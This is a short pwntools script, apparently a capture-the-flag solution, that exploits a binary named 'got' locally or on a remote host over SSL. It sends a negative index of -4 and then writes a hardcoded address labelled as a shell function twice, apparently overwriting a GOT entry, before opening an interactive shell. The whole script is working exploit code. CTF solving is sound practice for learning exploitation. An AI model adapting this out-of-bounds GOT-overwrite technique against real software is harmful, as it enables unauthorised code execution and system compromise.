from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./got"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _sendline(b'> ', str(-4).encode())
    _shell = 0x4012B8
    _send(b'correct spelling ?', p(_shell) * 2)
    check()

if __name__ == "__main__":
    main()
